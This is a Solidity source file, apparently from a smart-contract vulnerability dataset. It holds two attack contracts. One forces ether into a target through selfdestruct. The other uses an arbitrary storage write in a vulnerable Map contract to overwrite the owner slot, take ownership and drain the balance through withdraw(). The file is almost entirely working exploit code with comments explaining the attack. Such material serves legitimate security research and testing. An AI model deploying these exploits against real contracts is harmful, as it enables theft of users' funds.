pragma solidity ^0.4.24;

import "../dataset/access_control/mapping_write.sol";

// Forces ether into a target contract that has no payable entry point.
contract Forcer {
    constructor() public payable {}
    function boom(address target) public {
        selfdestruct(target);
    }
}

// Exploits the unrestricted arbitrary storage write in Map.set():
// the dynamic array `map` lets us write to storage slot 0 (owner)
// by choosing key = 2^256 - keccak256(slot(1)), hijacking ownership
// and draining the contract via withdraw().
contract MappingWriteAttack {
    Map public target;

    constructor(address _target) public {
        target = Map(_target);
    }

    function attack(uint256 key) public {
        // Overwrite owner (slot 0) with this contract's address.
        target.set(key, uint256(address(this)));
        // Now we are the owner: drain the balance to ourselves.
        target.withdraw();
    }

    function () public payable {}
}
